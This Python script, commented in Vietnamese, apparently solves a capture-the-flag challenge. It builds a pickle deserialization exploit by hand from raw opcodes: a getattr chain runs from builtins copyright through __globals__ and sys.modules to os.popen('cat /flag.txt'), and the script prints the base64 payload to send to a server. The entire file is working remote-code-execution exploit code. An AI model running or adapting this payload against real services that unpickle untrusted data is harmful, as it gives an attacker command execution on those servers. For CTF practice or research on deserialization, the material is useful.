import base64

# Các Opcode cơ bản của Pickle Protocol 0
MARK = b'('
TUPLE = b't'
REDUCE = b'R'

# Cấu trúc mã hóa chuỗi thành Pickle Unicode
def p_str(s):
    return b'V' + s.encode() + b'\n'

# Cấu trúc gọi một biến cục bộ trong builtins
def p_builtin(name):
    return b'cbuiltins\n' + name.encode() + b'\n'

# Gọi hàm func(arg1, arg2)
def p_call2(func_payload, arg1_payload, arg2_payload):
    return func_payload + MARK + arg1_payload + arg2_payload + TUPLE + REDUCE

# Gọi hàm func(arg1)
def p_call1(func_payload, arg_payload):
    return func_payload + MARK + arg_payload + TUPLE + REDUCE

# Gọi hàm func()
def p_call0(func_payload):
    return func_payload + b')R' # ')' là EMPTY_TUPLE

# ================= TẠO CHUỖI KHAI THÁC =================

# 1. Bắt đầu từ object 'copyright'
payload = p_builtin("copyright")

# 2. Lấy copyright.__class__
payload = p_call2(p_builtin("getattr"), payload, p_str("__class__"))

# 3. Lấy copyright.__class__.__init__
payload = p_call2(p_builtin("getattr"), payload, p_str("__init__"))

# 4. Lấy copyright.__class__.__init__.__globals__
payload = p_call2(p_builtin("getattr"), payload, p_str("__globals__"))

# 5. Lấy hàm .get() của __globals__ dict
payload = p_call2(p_builtin("getattr"), payload, p_str("get"))

# 6. Gọi __globals__.get("sys") => Lấy được module sys
payload = p_call1(payload, p_str("sys"))

# 7. getattr(sys, "modules")
payload = p_call2(p_builtin("getattr"), payload, p_str("modules"))

# 8. Lấy hàm .get() của sys.modules
payload = p_call2(p_builtin("getattr"), payload, p_str("get"))

# 9. sys.modules.get("os") => Lấy được module os
payload = p_call1(payload, p_str("os"))

# 10. getattr(os, "popen")
payload = p_call2(p_builtin("getattr"), payload, p_str("popen"))

# 11. os.popen("ls /")
payload = p_call1(payload, p_str("cat /flag.txt"))

# 12. getattr(os.popen("ls"), "read")
payload = p_call2(p_builtin("getattr"), payload, p_str("read"))

# 13. Thực thi read() để đọc kết quả chuẩn (stdout)
payload = p_call0(payload)

# 14. Kết thúc chuỗi opcode (STOP)
payload += b'.'

# Hiển thị payload hoàn chỉnh
print("Gửi chuỗi Base64 này cho máy chủ:")
print(base64.b64encode(payload).decode())